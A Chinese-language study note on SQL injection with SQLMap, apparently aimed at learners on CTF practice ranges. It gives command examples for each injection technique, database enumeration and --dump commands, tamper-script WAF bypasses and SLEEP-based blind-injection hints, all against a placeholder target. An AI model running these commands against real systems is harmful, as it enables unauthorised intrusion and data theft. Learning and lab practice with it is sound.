# Web 安全：SQL 注入与 SQLMap 实战笔记

SQLMap 的 `--technique` 参数决定了它将尝试哪种注入技术。默认会按 `BEUSTQ` 的顺序进行测试，你可以通过指定字母来**强制或限制**测试的类型，这对新手很有帮助，能让工具专注于你正在练习的特定漏洞。

## 1. 各注入类型的 SQLMap 写法

| 注入类型 (图中列举) | 对应 `--technique` 参数 | 实战命令示例 (以 `http://target.com/?id=1` 为例) |
| :--- | :--- | :--- |
| **联合注入** (UNION) | `U` | `sqlmap -u "http://target.com/?id=1" --technique=U --batch` |
| **报错注入** (Error-based) | `E` | `sqlmap -u "http://target.com/?id=1" --technique=E --batch` |
| **布尔盲注** (Boolean) | `B` | `sqlmap -u "http://target.com/?id=1" --technique=B --batch` |
| **时间盲注** (Time-based) | `T` | `sqlmap -u "http://target.com/?id=1" --technique=T --time-sec=5 --batch` |
| **堆叠注入** (Stacked) | `S` | `sqlmap -u "http://target.com/?id=1" --technique=S --batch` |
| **宽字节注入** | 需结合 `--tamper` | `sqlmap -u "http://target.com/?id=1" --tamper=unmagicquotes --charset=GBK --batch` |
| **二次注入** | 使用 `--second-order` | `sqlmap -r request.txt --second-order="http://target.com/profile" --batch` |
| **HTTP头注入** | 需提升 `--level` | `sqlmap -u "http://target.com/" --level=3 --batch` (会测试User-Agent/Referer) |

> **笔记要点**：
> *   `--time-sec`：在时间盲注时，可以自定义延迟秒数，方便观察响应。
> *   **宽字节注入**：本质是绕过转义，因此依赖 `--tamper` 脚本和 `--charset` 参数。
> *   **二次注入**：需要一个请求文件 (`-r`)，并指定数据最终会被再次读取的页面 (`--second-order`)。

## 2. SQLMap 常用命令速查

这是从基础检测到数据提取的完整流程，建议作为日常操作的“主干道”来记忆。

### 基础检测与目标指定
*   `-u "<URL>"`：指定目标URL（GET请求）。
*   `-r <request.txt>`：从文件加载完整的HTTP请求（适合处理POST、Cookie、复杂头信息）。
*   `--data="<POST_DATA>"`：指定POST请求体数据。
*   `--batch`：**推荐新手必加**，自动选择默认选项，避免扫描过程中被询问。

### 信息获取与数据枚举
*   `--dbs`：列出所有数据库。
*   `-D <DB> --tables`：列出指定数据库中的表。
*   `-D <DB> -T <TABLE> --columns`：列出指定表中的列。
*   `-D <DB> -T <TABLE> -C <COLUMNS> --dump`：导出指定列的数据。
*   `--current-db` / `--current-user`：获取当前数据库和用户。

### 性能与规避
*   `--level=<1-5>`：测试等级。级别越高，检测越全面（例如会测试Cookie、User-Agent等头注入），新手建议从1或3开始。
*   `--risk=<1-3>`：风险等级。越高越可能产生侵入性操作，默认1即可。
*   `--tamper=<script>`：使用脚本绕过WAF/过滤（如 `space2comment`，用于图中“绕过空格”的进阶练习）。
*   `--proxy="http://127.0.0.1:8080"`：设置代理，方便用Burp Suite观察流量。

## 3. 进阶技巧：绕过与脚本

你图中提到的“禁用等号/空格”等绕过，在SQLMap里通常依靠 `--tamper` 和 `--technique` 的组合。

*   **绕过空格**：`--tamper=space2comment`（用`/**/`替代空格）。
*   **绕过等号**：可以使用 `like`、`regexp` 或 `between` 的注入载荷，通过 `--tamper` 脚本自动处理，或指定 `--technique` 让工具生成不依赖等号的语句。
*   **Python脚本**：如果你想学习编写盲注脚本，可以先利用 `--technique=T` 确认时间盲注存在，然后分析SQLMap的 `--time-sec` 机制，自己用 `requests` 库构造 `IF(...,SLEEP(5),0)` 的请求来判断字符。

## 4. 新手避坑指南

*   **目标参数要明确**：尽量用 `-p` 指定要测试的参数（如 `-p id`），避免SQLMap测试无关参数浪费时间和触发WAF。
*   **目标文件 (`-r`) vs 直接URL (`-u`)**：当目标需要登录（Cookie）或有复杂请求头时，务必用Burp Suite抓包保存为文件，使用 `-r` 来1:1模拟浏览器请求，这比手动拼 `--cookie` 更可靠。
*   **CTFHub/BUU/Burp**：你截图里提到的靶场，练习时多利用 `--flush-session` 清空缓存重试，或 `--level=3` 来测试更隐蔽的注入点。
